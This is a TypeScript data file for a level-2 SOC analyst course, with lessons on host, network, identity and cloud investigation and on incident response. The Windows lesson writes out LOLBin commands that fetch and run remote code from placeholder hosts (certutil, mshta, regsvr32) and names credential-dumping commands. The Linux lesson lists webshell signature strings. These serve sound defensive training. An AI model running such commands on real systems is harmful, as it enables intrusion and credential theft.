// ============================================================
// CyberRange SOC — Academy curriculum · Level 2
// SOC Analyst L2 — Investigation & Response. 11 deep lessons.
// ============================================================
import type { AcademyTrack } from './academy-types'

export const L2_TRACK: AcademyTrack = {
  code: 'SOC-201',
  name: 'SOC Analyst Level 2 — Investigation & Response',
  tier: 'L2',
  examId: 'medium',
  blurb: 'The investigation bench: deep Windows and Linux artifact analysis, network traffic forensics, MITRE ATT&CK fluency, operational threat intelligence, malware triage, identity attacks, cloud monitoring, vulnerability management, and running containment end to end.',
  lessons: [
    // ----------------------------------------------------------
    {
      id: 'l2-01', title: 'Windows investigation deep-dive: Sysmon, registry, LOLBins', mins: 10,
      sections: [
        { h: 'Sysmon: the event log that pays the bills', md: `**Sysmon** (System Monitor) is the free Microsoft driver that turns Windows into a telemetry firehose. The event IDs an L2 must read without hesitation:
| ID | Event | Pivot it answers |
| --- | --- | --- |
| 1 | Process creation (+command line, parent, hash) | Who launched what, from where |
| 3 | Network connection | Which process talked to which IP |
| 8 | CreateRemoteThread | Code injection |
| 10 | ProcessAccess | Credential theft (LSASS access!) |
| 11 | File creation | Where the payload landed |
| 13 | Registry value set | Run-key persistence |
| 22 | DNS query | C2/DGA domains per process |
| 25 | Process tampering | Process hollowing hints |` },
        { h: 'The process tree tells the infection story', md: `Read a compromise bottom-up by parentage: \`outlook.exe → winword.exe → cmd.exe → powershell.exe -enc <base64> → dropper.exe\` narrates *phishing → macro → encoded PowerShell → payload* in one glance. Attackers use **process injection** (event 8) and **hollowing** (event 25) precisely to break this story — a legit-signed \`svchost.exe\` with a bizarre command line or no service context is the tell. When the tree is broken, pivot on **hash + network + timeline** instead.` },
        { h: 'LOLBins: abuse of the signed and trusted', md: `Living-off-the-land binaries execute attacker intent **without dropping new files**. The classics and their tells:
- \`certutil.exe -urlcache -f http://x/p.exe\` — a certificate tool downloading files
- \`mshta.exe http://x/evil.hta\` — HTML app engine executing remote script
- \`rundll32.exe javascript:...\` — running script via a DLL loader
- \`regsvr32.exe /i:http://x.sct\` — "squiblydoo"
- \`bitsadmin.exe /transfer\` — download via the update service
Detection signature in one line: **system binaries performing network operations** (pair Sysmon 1 with Sysmon 3 by process GUID).` },
        { h: 'Registry: persistence and forensics gold', md: `Persistence keys to check on every compromised host: the **Run/RunOnce** keys (HKCU and HKLM \`...\\CurrentVersion\\Run\`), services (\`...\\CurrentVersion\\Services\`), Winlogon shell/userinit, image hijacks (\`Image File Execution Options\` debugger entries), and scheduled task registry traces. Forensic value beyond persistence: **ShimCache/AmCache** (program execution history), **MRU lists**, and typed paths record user activity long after logs roll.` },
        { h: 'Credential theft signatures', md: `The moment an attacker touches **LSASS** the incident changes severity: Sysmon **EID 10** with \`TargetImage: lsass.exe\` from anything other than AV/EDR (and \` grantedAccess 0x1010\` patterns) is the mimikatz-family signature — dump credentials → pass-the-hash → lateral movement is minutes away. Similar weight: \`reg save HKLM\\SAM/SYSTEM\`, \`ntdsutil\` snapshots of NTDS.dit, and \`vssadmin\` shadow-copy abuse on a DC. Any of these on a domain controller = all-hands incident.` },
        { h: 'Scheduled tasks, services and WMI persistence', md: `Three persistence mechanisms beyond registry: **scheduled tasks** (event 4698, or schtasks at creation; watch for tasks running from \`\\Temp\`), **new services** (event 7045 with a binary path in a user-writable directory), and **WMI event subscriptions** (the stealthiest — filter + consumer in \`root\\subscription\`, no new files). L2 closeout of any endpoint compromise includes sweeping all three across the fleet, not just the patient zero.` },
      ],
      tips: [
        'Sysmon Event 10 targeting lsass.exe from a non-EDR process is a severity-changing finding — treat it as confirmed credential theft and escalate immediately.',
        'Pair Sysmon 1 with Sysmon 3 by process GUID: "system binary making network connections" catches most LOLBin abuse in one query.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-02', title: 'Linux and macOS investigation', mins: 9,
      sections: [
        { h: 'Linux compromise triage: the ordered sweep', md: `A disciplined host sweep in order: (1) \`ps auxf\` — process tree, look for shells under daemons; (2) network: \`ss -tulpn\`, \`lsof -i -P\` — listeners and egress that should not exist; (3) persistence: \`crontab -l\` for every user, \`/etc/cron*\`, \`systemctl list-timers\`, user systemd units, \`~/.ssh/authorized_keys\`; (4) file drops: \`/tmp\`, \`/dev/shm\`, \`/var/tmp\`, recently modified binaries (\`find / -mtime -2 -type f -executable\`); (5) integrity: immutable bits (\`lsattr\`), replaced binaries (debsums/rpm -Va); (6) accounts: new users, UID 0 duplicates, sudoers changes.` },
        { h: 'Reading the logs like a detective', md: `\`/var/log/auth.log\` gives the authentication story: brute-force patterns, successful logins from strange IPs (\`Accepted publickey\`/\`password\`), and \`sudo\` escalation. \`/var/log/syslog\` timestamps correlate system events. Web compromise lives in access logs — look for **odd URI patterns** (long encoded paths, \`/uploads/shell.php\`, \`POST\` spikes to one script), suspicious **user-agents** (\`sqlmap\`, \`python-requests\`, \`curl/\`), and error 500s following successful uploads. \`journalctl --since\` + \`-u <unit>\` reconstructs service-level timelines.` },
        { h: 'Webshells', md: `A webshell is attacker code executing on your web tier. Signatures: new files under web roots (\`find /var/www -mtime -7\`), PHP files containing \`eval(base64_decode\`/\`system(\`/\`passthru\`, unexpected outbound connections from \`www-data\` or \`apache\` processes (the smoking gun — web servers are not SSH clients), and access-log lines showing **parameterized GET/POST to a static-looking file**. Response: isolate, snapshot for forensics, identify entry vector (unpatched CVE? upload bypass? stolen FTP creds?), then sweep every other web root for the same signature.` },
        { h: 'macOS specifics', md: `macOS attacks increasingly mirror enterprise Windows patterns. Telemetry: **Unified Log** (\`log show\`), audit (OpenBSM), and EDR. Persistence locations: **LaunchAgents/LaunchDaemons** (\`~/Library/LaunchAgents\`, \`/Library/Launch*\`), login items, shell profiles. Abuse of legit tools: \`osascript\` (AppleScript execution), \`curl\` download chains, \`dnscrypt\`, and signed-but-abused binaries. Identity risk concentrates in **Entra ID/Okta** sessions — the macOS endpoint often matters as the *origin of a stolen session cookie* (infostealers love Safari/Chrome cookies).` },
        { h: 'Anti-forensics and what it looks like', md: `Attackers tamper: \`rm\` on logs (check file existence vs journal), \`touch -t\` timestamp forging (compare file mtime vs journal/inode metadata), history file truncation (\`HISTSIZE=0\` in env or empty \`.bash_history\` with recent \`w\` activity), hidden files/directories (\`/tmp/. \`, names with leading dots), and **timestomping** of binaries. Anti-forensics is itself evidence — a truncated history is a confession; preserve volatile data (\`ps\`, \`ss\`, memory) before it degrades.` },
      ],
      tips: [
        'The single highest-signal Linux check: outbound connections owned by web/service accounts. A web server process running an SSH client is never legitimate.',
        'Preserve volatile evidence first (ps, ss, memory) — Linux logs and process state do not survive reboots or log rotation.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-03', title: 'Network traffic analysis: pcap, Wireshark and Zeek', mins: 10,
      sections: [
        { h: 'Why packet-level evidence beats logs alone', md: `Logs tell you what a *sensor* thought happened; a **pcap** tells you what actually crossed the wire. L2 pulls pcaps when: logs disagree with each other, malware behavior needs confirming (what did that beacon actually send?), data exfiltration needs quantifying (bytes out, exactly), or an intruder may have planted fake log events. Full packet capture is expensive — most shops capture selectively (DMZ, egress, DMZ-to-core) and retain days, so request captures **early** before they roll off.` },
        { h: 'Wireshark: the five filters that do 90% of the work', md: `\`\`\`
ip.addr == 203.0.113.7            # everything to/from a host
http.request                       # all web requests
dns                                # DNS story
tcp.flags.syn == 1 && tcp.flags.ack == 0   # connection attempts (scans)
tcp.stream eq 42                   # follow one conversation
\`\`\`
Method for any investigation: filter the suspect host → sort by time → **Follow TCP stream** on the interesting conversation → read the request/response exchange like a transcript. Export objects (File → Export Objects → HTTP) to recover payloads without leaving Wireshark.` },
        { h: 'TLS-encrypted traffic: read the metadata', md: `You can still see: the **SNI** (destination hostname), **JA3 client / JA3S server** fingerprints (identify the TLS client library — malware differs from browsers), certificate details (self-signed? wildcard? fresh?), connection timing and volume. A "browser" process presenting a Python-requests JA3 is a lie; a fresh domain with a Let's Encrypt cert and non-browser JA3 is your C2. **JA3/JA4** matching against threat intel feeds is the modern pivot.` },
        { h: 'Zeek: network metadata at scale', md: `**Zeek** (formerly Bro) generates structured logs from traffic: \`conn.log\` (every connection: who, where, bytes, duration), \`dns.log\`, \`http.log\`, \`ssl.log\` (incl. JA3), \`files.log\` (file transfers carved from traffic, with hashes!), and \`weird.log\`. Zeek turns a pcap problem into a *query* problem: "all SSL connections to domains registered < 30 days ago" or "conn.log pairs with near-identical byte counts every 60s" — the beaconing hunt in one join.` },
        { h: 'Beaconing math: proving C2 with data', md: `Beacon detection = **interval regularity + low jitter + long dwell**. In \`conn.log\`, group by (src, dst, dst_port); compute the **standard deviation of inter-connection deltas** relative to the mean (coefficient of variation). Human traffic is bursty (high CV); machine callbacks are metronomic (low CV). Add corroborators before declaring: destination domain age, JA3 match, bytes-per-session pattern, and the process on the endpoint (EDR join). One regular beacon is suggestive; three independent corroborators is a finding.` },
        { h: 'Tunneling and exfil patterns', md: `- **DNS tunneling**: many TXT queries to one domain, high-entropy subdomains, unusual query lengths (>50 chars)
- **ICMP tunneling**: oversized, constant-size ICMP payloads
- **Domain fronting**: SNI of a legit CDN, Host header of the C2
- **Slow-drip exfil**: small persistent outbound transfers to cloud storage (fronting on archive/backup endpoints)
- **QUIC abuse**: everything above on UDP/443, invisible to TCP-only appliances
The quantitative question for each: bytes out over time, versus that host's own baseline.` },
      ],
      tips: [
        'Request pcaps early — capture retention is usually days, and the moment you need it most is the moment it is already rolling off.',
        'CV (stddev/mean) of connection intervals under ~0.2 with dozens of samples = machine-timed. Then corroborate with domain age and JA3 before declaring C2.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-04', title: 'MITRE ATT&CK in depth', mins: 9,
      sections: [
        { h: 'The structure: tactics, techniques, procedures', md: `**ATT&CK** is a knowledge base of adversary behavior organized as: **Tactics** (the *why* — the attacker's goal at a stage: Initial Access, Execution, Persistence, Privilege Escalation, Defense Evasion, Credential Access, Discovery, Lateral Movement, Collection, Command & Control, Exfiltration, Impact) → **Techniques** (the *how* — T1566 Phishing, T1059 Command & Scripting Interpreter) → **Sub-techniques** (T1566.002 Spearphishing Link). **Procedures** are the specific implementations by real actors. Enterprise matrices cover Windows/Linux/macOS/Cloud/Network/IaaS/Containers.` },
        { h: 'From alert to technique: the mapping discipline', md: `Map **observed behavior**, not malware names. A "PowerShell downloading a script" is not one technique — the download is **T1105 Ingress Tool Transfer**, the execution is **T1059.001 PowerShell**, the encoding is **T1027 Obfuscation**. The mapping questions: what did the attacker *want* (tactic), what *mechanism* did they use (technique), what *evidence* proves it (your artifacts)? A technique mapping without an evidence reference is an opinion; with one, it is intelligence.` },
        { h: 'Using ATT&CK as an investigation checklist', md: `When scoping a compromise, walk the tactics as questions: How did they get in (Initial Access)? What ran (Execution)? How do they stay (Persistence — check Run keys, tasks, services, WMI)? How do they hide (Defense Evasion — log clearing, LOLBins)? What did they take (Credential Access — LSASS, Kerberoasting)? Where did they go (Lateral Movement — 4624 type 3, SMB, WinRM)? The matrix converts "I don't know what else to check" into a systematic sweep.` },
        { h: 'Detection coverage and gap analysis', md: `Mature SOCs map every detection rule to its technique IDs, producing a **coverage heatmap**. Gaps — unmonitored techniques relevant to your threat model — drive detection-engineering priorities. As L2 you feed this loop: every incident post-mortem should answer "which techniques did the attacker use, which did we detect, which did we miss?" That answer becomes next quarter's detection backlog.` },
        { h: 'ATT&CK in communications', md: `ATT&CK IDs are a shared professional language: "\`T1021.001 RDP\` lateral movement from WS-FIN-04 to DC-01" is instantly precise to any SOC, vendor, or auditor. Use IDs *plus* plain-language names (never IDs alone — say the technique too). For leadership, translate tactics into business phases: "they have credentials (Credential Access) and are moving toward the servers (Lateral Movement)" — the tactic names are already nearly plain English.` },
      ],
      tips: [
        'Map behavior, not malware brand names. "Emotet" tells you nothing durable; "T1566.001 + T1059.001 + T1105" describes a repeatable pattern you can detect.',
        'In every post-incident review, list which ATT&CK techniques were used, detected, and missed. That list is your detection backlog.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-05', title: 'Threat intelligence operations', mins: 9,
      sections: [
        { h: 'The intelligence pyramid: strategic to tactical', md: `**Strategic intel** — who attacks our industry, why, with what appetite (feeds executive risk decisions). **Operational intel** — campaigns, TTPs, actor profiles (feeds detection engineering and hunt priorities). **Tactical intel** — the atomic observables: hashes, IPs, domains, URLs (feeds block lists and alert enrichment). L2 mostly consumes tactical + operational. The failure mode to avoid: drowning in tactical IOCs that decay in days while ignoring TTPs that never expire.` },
        { h: 'The Pyramid of Pain', md: `Bianco's pyramid ranks indicators by how much they *hurt* the attacker when you block them:
| Indicator | Attacker pain | Why |
| --- | --- | --- |
| Hash | Trivial | Recompile = new hash |
| IP | Easy | Cheap to rotate |
| Domain | Simple | Small cost |
| Network/host artifacts | Annoying | Must retool |
| Tools | Challeng | Must rewrite |
| **TTPs** | **Hurts** | Must retrain and rethink |
Chasing IPs/hashes blocks yesterday's attack. Matching TTPs (behavior patterns) catches tomorrow's. Every escalation you write should climb the pyramid one level above raw IPs.` },
        { h: 'IOC lifecycle and confidence', md: `An IOC is born (observed in an incident or feed), **enriched** (context: malware family, campaign, first/last seen), **scored** (confidence: single-source low → multi-source corroborated high), **applied** (block lists, detections, hunts), then **decays** (attackers rotate infrastructure; stale IPs get reassigned to innocent customers). Retiring IOCs on schedule matters as much as adding them — a firehose without decay becomes a false-positive machine. Record source and timestamp with every indicator in your tickets.` },
        { h: 'Attribution: read it with professional skepticism', md: `Vendor reports say "APT-41 or a proxy thereof did X". Attribution chains (infrastructure overlap → tooling overlap → tradecraft) are probabilistic and political. As an operator: **copy the TTPs, cite the attribution**. Your job is response, not geopolitics — but the *campaign* context ("this actor exfiltrates for espionage, does not deploy ransomware") does change your containment posture, so consume campaign reporting seriously while holding names loosely.` },
        { h: 'Feeding and consuming intel in a SOC', md: `Inputs: commercial feeds, ISAC/sector sharing, open sources (abuse.ch, OTX), vendor reports, and **your own incidents** (the highest-fidelity source you will ever have). Outputs your SOC should produce: IOC packages for blocking, TTP mappings for detection engineering, and incident summaries for the sector. Standards: **STIX/TAXII** for machine exchange, MISP for collaborative management. The operational test of intel: did it change a decision (block, hunt, patch) within its lifetime?` },
      ],
      tips: [
        'Before blocking any feed-supplied IOC, check its age. IPs older than ~6 months without re-validation are often innocent reassignments — FP generators.',
        'Every incident you close should produce at least one pyramid-climbing indicator: a network artifact, a tool signature, or a TTP-based detection idea.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-06', title: 'Malware triage and families', mins: 9,
      sections: [
        { h: 'Triage ≠ full RE: what L2 must extract', md: `L2 malware triage answers five questions, not "reverse the binary": (1) **What is it?** family/class via TI and sandbox; (2) **What does it do?** behaviors that matter — persistence, C2, credential access; (3) **Where did it come from?** dropper chain and entry vector; (4) **Where else is it?** sweep by hash, then by *behavior* (hashes mutate); (5) **What IOCs do we extract?** domains, IPs, mutexes, JA3, persistence locations. Full reverse-engineering is L3/malware-team work.` },
        { h: 'The delivery chain: droppers, loaders, payload', md: `Modern malware is staged: a **dropper** (small, often script or macro) fetches a **loader/stager** (packs/unpacks in memory) which runs the **payload** (stealer/RAT/ransomware). Each stage may live on disk only briefly — hence "fileless" attacks that keep everything in PowerShell/memory. Investigation consequence: the hash you caught is *one stage*; hunt the neighbors (what downloaded it? what did it download? what did it inject into?). A single-stage hunt is how patient zero's peers stay compromised.` },
        { h: 'Families you should recognize on sight', md: `- **Infostealers** (RedLine, Raccoon, Lumma): grab browser passwords/cookies; follow-up = session hijack logins
- **RATs** (AsyncRAT, Quasar, Remcos): full remote control, keylogging
- **Loaders** (Emotet-class, Qakbot heritage): distribute whatever pays
- **Ransomware** (LockBit-class, BlackCat/ALPHV): encrypt + double-extort; exfil happens *before* encryption
- **Wipers**: destruction, no ransom — nation-state flavored
Family identification guides response: a stealer means credential resets everywhere; a RAT means host rebuild + C2 blocking; ransomware means IR activation and executive escalation immediately.` },
        { h: 'Sandboxing and detonation discipline', md: `Detonate **only** in isolated VMs or commercial sandboxes (ANY.RUN, vendor detonation), never on corporate endpoints or "a spare laptop". Read the sandbox report in order: network (C2? exfil?), filesystem (drops? persistence?), registry, process tree, then **mutexes and JA3** — the best sweep pivots. Caveats: modern malware **detects sandboxes** (sleeps, checks for VM artifacts, geofences) — a boring detonation is not an all-clear, only one data point. Pair with static TI on the hash and strings.` },
        { h: 'Ransomware-specific playbook points', md: `The moment ransomware is suspected: (1) isolate — network containment on affected hosts *before* anything else (it spreads laterally via SMB in minutes); (2) check **backups immediately** (offline/immutable status determines the company's fate); (3) preserve evidence (ransom notes, encrypted samples, C2 IOCs); (4) engage IR leadership, legal, and executives — extortion is a business crisis, not just IT; (5) hunt for the *pre-encryption* intrusions: ransomware is the finale; the actor was usually inside for weeks (exfil, credential theft, initial access brokering). Never pay-rush: legal/comms own that decision, not the SOC.` },
      ],
      tips: [
        'A quiet sandbox detonation is NOT an all-clear — modern malware sandboxes-detects and sandboxes-sleeps. Corroborate with TI, strings, and the delivery chain.',
        'When you catch ransomware encryption in progress, network isolation beats forensics. You cannot investigate an estate that finished encrypting.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-07', title: 'Identity attacks: Kerberos, tokens, MFA and OAuth', mins: 10,
      sections: [
        { h: 'Kerberos attacks on Active Directory', md: `**Kerberoasting**: request service tickets (any authenticated user can), crack them offline — weak service-account passwords fall in minutes; fix with 25+ char passwords/gMSA. **AS-REP roasting**: accounts with "no pre-auth required" leak crackable hashes. **Golden ticket**: forged TGT using the **KRBTGT** hash — total domain control until KRBTGT resets (twice!). **Silver ticket**: forged service ticket for targeted access. **DCSync**: mimicking DC replication to dump the entire credential database. Detection anchors: event 4769 with RC4 encryption for Kerberoasting, 4768/4769 anomalies, replication attempts from non-DC hosts.` },
        { h: 'Pass-the-hash and friends', md: `Windows authentication leaks reusable material: **Pass-the-Hash** (use the NTLM hash directly, no password needed), **Pass-the-Ticket** (stolen Kerberos tickets), **Overpass-the-hash** (hash → ticket). These are why "reset the password" alone does not evict an attacker — **active sessions and tickets must be revoked too**. Detection: NTLM logons (4624 type 3, NTLM protocol) from unusual hosts/workflows, especially toward servers; 4624 with logon process \`NtLmSsp\` at scale.` },
        { h: 'Impossible travel and session hijack', md: `The "two countries in 8 minutes" pattern usually means one of three things: stolen **session cookies** (infostealer output — MFA was never challenged because the session was already authenticated), credential + MFA fatigue, or a corporate VPN/proxy exit confusing geo. Investigation order: which auth method (session cookie = steal; password+MFA = fatigue/real compromise), device fingerprint vs known device, then session revocation, credential reset, MFA re-enrollment, and a search for the *originating* infostealer infection on the user's endpoints.` },
        { h: 'MFA fatigue and adversary-in-the-middle', md: `**MFA push bombing**: spam approval prompts until a user taps yes (or an org auto-approves). **AiTM phishing**: proxy pages (Evilginx-class) sit between user and the real login, harvesting the **session token** — password AND MFA pass and the attacker still owns the session. Defenses: number matching, phishing-resistant MFA (FIDO2/passkeys — bound to origin, un-phishable), conditional access. Detection from the SOC side: impossible-travel with session-cookie auth, new device fingerprints on privileged accounts, tokens used from hosting-ASNs.` },
        { h: 'Cloud identity: OAuth and consent abuse', md: `Modern identity attacks abuse **trust rather than passwords**: malicious OAuth apps granted "read all mail/files" via consent phishing; stolen tokens replayed from attacker infrastructure; dormant guest accounts reactivated. Red flags in Entra ID sign-in logs: \`Low (or medium) risk\` but new country + new device + hosting ASN; consent grants to apps with broad scopes (\`Mail.Read\`, \`Files.Read.All\`) and publisher unverified. Response: revoke tokens/sessions, disable the app grant, review mailbox rules and forwarding the app may have planted.` },
        { h: 'Identity incident response order', md: `The eviction sequence that actually works: (1) **revoke sessions/tokens first** (kills current access), (2) reset the password, (3) re-enroll MFA if token theft suspected, (4) audit and remove OAuth grants + mailbox rules/forwarding, (5) hunt for the origin (endpoint infostealer? phishing? AiTM?), (6) check what the identity touched while owned (mail, files, admin actions) — that is your breach scope. Doing (2) without (1) leaves the attacker comfortably inside the existing session.` },
      ],
      tips: [
        'Password reset alone does not evict an attacker — active sessions and Kerberos tickets survive it. Revoke sessions/tokens FIRST, then reset.',
        'Impossible travel authenticated by session cookie means infostealer. Pivot to hunting the endpoint for the stealer infection, not just the login anomaly.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-08', title: 'Cloud security monitoring', mins: 9,
      sections: [
        { h: 'The shared responsibility inversion', md: `In cloud, the SOC monitors an **API surface** instead of (mostly) a network. Your telemetry is control-plane logs: **AWS CloudTrail** (every API call: who, from where, what action on which resource), **Azure Activity Log + Entra ID sign-in logs**, GCP Cloud Audit Logs. The novel cloud attack classes are mostly *identity and misconfiguration* abuse — because in cloud, a stolen credential is the new exploit.` },
        { h: 'The high-value events', md: `- \`CreateAccessKey\` / \`CreateUser\` / \`AttachUserPolicy\` / \`PutRolePolicy\` — persistence via new credentials
- \`ConsoleLogin\` from unusual ASN/country — especially **root** (\`<root_account>\` should be quiet, MFA-enforced)
- S3 \`GetObject\` bulk patterns / \`PutBucketPolicy\` public (\`Principal: "*"\`) — exposure and exfil
- \`UpdateLoginProfile\` — attacker locking out the real user
- Entra: \`Add app ...\` service principal with broad API permissions; consent grants
- Disabled CloudTrail (\`StopLogging\`/DeleteTrail) — a page-worthy event by itself` },
        { h: 'Cloud attack patterns worth memorizing', md: `**Credential compromise → key abuse from outside**: access keys leak (GitHub commits, infostealers), then scripted API calls from hosting providers (no MFA on API keys!). **Consent phishing**: malicious OAuth app granted tenant-wide data access. **Public storage exposure**: buckets/storage misconfigured public, found by scanners within *hours*. **Cryptojacking**: stolen credentials launch GPU instances. **Cross-account pivot**: compromised vendor account assumed-role into yours. Each has a distinct log signature in the list above.` },
        { h: 'Guardrails the SOC relies on', md: `Cloud defense-in-depth that your alerts sit on top of: **IAM least privilege** (no wildcard policies), **MFA everywhere** (especially break-glass), guardrails like SCPs/conditional access, **CIS benchmark** configuration baselines, and CSPM tooling flagging public exposure. When you investigate a cloud alert, the fastest context is "what *should* this identity do?" — the policy document — versus what the logs show it *doing*.` },
        { h: 'Investigation workflow for cloud incidents', md: `(1) Identify the identity (IAM user? role? service principal?) and its legitimate baseline; (2) pull the full activity timeline for that identity (CloudTrail/Entra filtered by principal); (3) identify affected resources (what was read/created/modified — quantify data accessed); (4) contain: revoke keys (note: access keys can be *deactivated*, preserving evidence, before deletion), revoke sessions, quarantine resources; (5) root-cause the credential leak (repo scan, phishing, insider); (6) harden: policies, guardrails, detections from the TTPs observed.` },
      ],
      tips: [
        'CloudTrail `StopLogging` or trail deletion is page-worthy on its own — attackers disable the camera before acting.',
        'Deactivate stolen access keys first (preserves evidence), delete later. And assume any key committed to a repo is burned — rotate immediately.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-09', title: 'Vulnerability management for responders', mins: 8,
      sections: [
        { h: 'The triage stack: CVSS, EPSS, KEV', md: `**CVSS** scores technical severity (0–10) but is context-blind — a 9.8 on an unreachable internal service is paperwork. **EPSS** gives the *probability* of exploitation in the wild in the next 30 days — a better ranker. **KEV** (CISA Known Exploited Vulnerabilities catalog) is ground truth: being actively exploited *now*. Working priority order: **KEV > high-EPSS > high-CVSS on exposed assets > everything else**. A 7.2 KEV outranks a 9.8 non-KEV every single time.` },
        { h: 'Exposure changes everything', md: `The same CVE on an internet-facing exchange server and on a lab VM are different incidents. Triage questions: is the asset **internet-exposed** (check egress/ingress maps, external scan data)? does it hold or access **sensitive data**? is there a **workaround/mitigation** (virtual patching at WAF, feature disable) while the patch schedules? Asset criticality + exposure + exploitability = response priority, and it feeds who gets paged.` },
        { h: 'Vulnerability-driven incidents', md: `When exploitation of a specific CVE is *detected* (not just patched), the workflow shifts to incident response: contain the exploited host, hunt for the exploitation signature across the estate (specific URIs/user-agents for web exploits; process chains for local privilege escalation), assume persistence until proven otherwise, and treat applied patches as *eradication*, not the finish line. Patching evicts the *vulnerability*; only investigation evicts the *intruder*.` },
        { h: 'Working with IT and scanners', md: `The SOC's role in the vulnerability program: validate scanner noise (auth vs unauth scans cause FPs), correlate "vulnerable asset" lists with exposure data, escalate KEV-infra cases with response deadlines, and — the high-value L2 contribution — report **detection coverage** for top CVEs: "if someone exploits this, do we alert?" A vulnerability nobody can detect being exploited is a leap of faith.` },
        { h: 'Zero-days and emergency response', md: `When a zero-day lands in the news cycle (vendor advisory, CISA emergency directive): (1) inventory exposure — *do we run the affected versions?* — within hours, not weeks; (2) apply mitigations (WAF rules, feature disable, network blocks on exploit signatures); (3) hunt retroactively — the zero-day may have been used *before* disclosure (check for the exploit IOCs over the past months of logs); (4) track patch progress to closure. This loop is the SOC at its most visible to executives.` },
      ],
      tips: [
        'KEV beats CVSS. A 7.5 in the Known Exploited Vulnerabilities catalog is a bigger emergency than a 9.8 that has never been seen in the wild.',
        'Patching removes the vulnerability, not the intruder. Any confirmed exploit requires an investigation for persistence and follow-on activity.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-10', title: 'Containment, eradication and recovery', mins: 9,
      sections: [
        { h: 'Containment decisions: speed vs evidence', md: `Containment choices trade blast-radius against evidence loss. **Network isolation** (EDR containment, switch port, security group) stops spread while preserving disk/memory — the default. **Power-off** destroys memory evidence (encryption keys, injected code) — reserve for ransomware actively encrypting or destructive attacks. **Account disable** halts identity abuse but tips the attacker that they are seen. Document the decision + rationale + timestamp for each action: in the post-incident review, the containment timeline is the spine of the story.` },
        { h: 'Systematic containment for confirmed compromise', md: `A confirmed endpoint compromise triggers: isolate host → capture volatile data (if forensics-capable) → block C2 IOCs (domain, IP, JA3) at proxy/DNS/firewall → hunt those IOCs fleet-wide → identify and reset compromised credentials → purge persistence (tasks, services, Run keys, WMI subs). For identity compromise: revoke tokens/sessions → reset → re-enroll MFA → audit OAuth grants and mailbox rules. For email campaigns: purge + block + recipient sweep (opened/clicked/submitted).` },
        { h: 'Eradication: removing the root cause', md: `Eradication means the attacker's *mechanism of return* is gone: every persistence point removed, every exploited vulnerability patched or mitigated, every dropped tool located (by hash **and behavior**), and stolen credentials rotated. The question that gates exit from eradication: *"if the attacker still had their stolen key, could they get back in?"* If yes, you are not done. Cross-reference: persistence found on patient zero → sweep the same technique across all plausible targets.` },
        { h: 'Rebuild vs clean', md: `Industry answer for endpoints: **rebuild (reimage) compromised hosts** — the cost of missing one implant on a "cleaned" box exceeds the cost of an hour of reimaging. Cleaning is acceptable only for clearly-bounded cases (a browser commodity infection fully removed by EDR quarantine, with corroborating clean telemetry). Servers have different math (business criticality, rebuild complexity) — that decision belongs to IR leadership with your evidence in hand. When in doubt, rebuild; when rebuilding is impossible, forensic-grade verification.` },
        { h: 'Recovery and the recurrence watch', md: `Recovery restores service *under monitoring*: systems rejoin production, data restored from clean backups, and heightened detections watch the attacker's known TTPs for weeks. Set explicit **recurrence indicators** (C2 domains, accounts, tools) with alert thresholds; agree the watch period (30–90 days) up front. The incident formally closes when the watch expires clean — not when the services come back.` },
        { h: 'Writing the incident report', md: `The final deliverable: executive summary (what happened, business impact, in plain language), timeline (all times UTC, sourced), scope (assets/users/data), root cause and entry vector, what worked/failed in detection and response, and a numbered remediation plan with owners and deadlines. Write it so a non-technical executive can read page one, and a peer analyst can reconstruct your investigation from the rest. This document outlives the incident — audits, insurers, and courts may read it.` },
      ],
      tips: [
        'Default containment is network isolation — it stops the attack but preserves memory evidence. Power-off is for ransomware actively encrypting, almost nothing else.',
        'The eradication exit question: "if the attacker still had their stolen key, could they get back in?" Yes = not done.',
      ],
    },
    // ----------------------------------------------------------
    {
      id: 'l2-11', title: 'Incident documentation and stakeholder communication', mins: 8,
      sections: [
        { h: 'The timeline is the investigation', md: `Every incident report is anchored by a **timeline**: timestamp (UTC), event, evidence source, confidence. Build it *as you go*, not at the end — memory is a lossy log store. Each entry cites its source (alert ID, log query, EDR event), and disputed facts are marked with confidence levels (confirmed / assessed / suspected). The timeline forces discipline: gaps in it are gaps in coverage or understanding, and they surface as "what happened between 02:14 and 03:40?" — the questions that matter.` },
        { h: 'Audiences and their languages', md: `| Audience | They need | Your register |
| --- | --- | --- |
| SOC peers | IOCs, queries, artifacts | Technical, complete |
| IR lead | Phase, scope, next actions | Operational |
| Executives | Business impact, risk, decisions | Plain, no acronyms |
| Legal/insurance | Facts, times, evidence custody | Precise, neutral |
| Users | What to do, by when | Short, kind, zero blame |
One incident, five translations. The executive version answers three questions: are we ok, will we be ok, and what does it cost?` },
        { h: 'Status updates during a live incident', md: `Cadence beats completeness: a brief update on a fixed rhythm (e.g. every 30–60 min for a major incident) even when it says "still scoping, no change". Format: what we know / what we are doing / what we need / next update time. Never let silence create a vacuum — vacuums get filled by rumor, and rumor reaches executives first. All incident comms belong in the designated channel (war room chat), never scattered across DMs.` },
        { h: 'Evidence handling basics', md: `Even mid-incident, evidence discipline starts: capture **copies** (logs exported, memory images, disk images) with timestamps and hashes; record who handled what and when (chain of custody); store in the incident evidence repository; never work on originals. Cases sometimes become legal matters months later — a report that cannot cite preserved evidence collapses exactly when it matters most. The habit costs minutes; the omission can cost the case.` },
        { h: 'The post-incident review that actually changes things', md: `Run it **blameless** within days while memory is fresh: timeline walkthrough, detection performance (what fired, what was missed, how long each phase took), response quality, and — the part that changes the future — **action items with owners and dates**: new detections, log-source fixes, patch/process changes. Review the action items at 30/90 days. A post-incident review without tracked follow-through is theater.` },
      ],
      tips: [
        'Build the incident timeline as you investigate, not at the end. Each line: UTC timestamp + event + evidence source + confidence.',
        'During a major incident, a "no change, still scoping, next update in 60 min" message is worth sending. Silence breeds rumor, and rumor outruns truth.',
      ],
    },
    // ----------------------------------------------------------
  ],
}
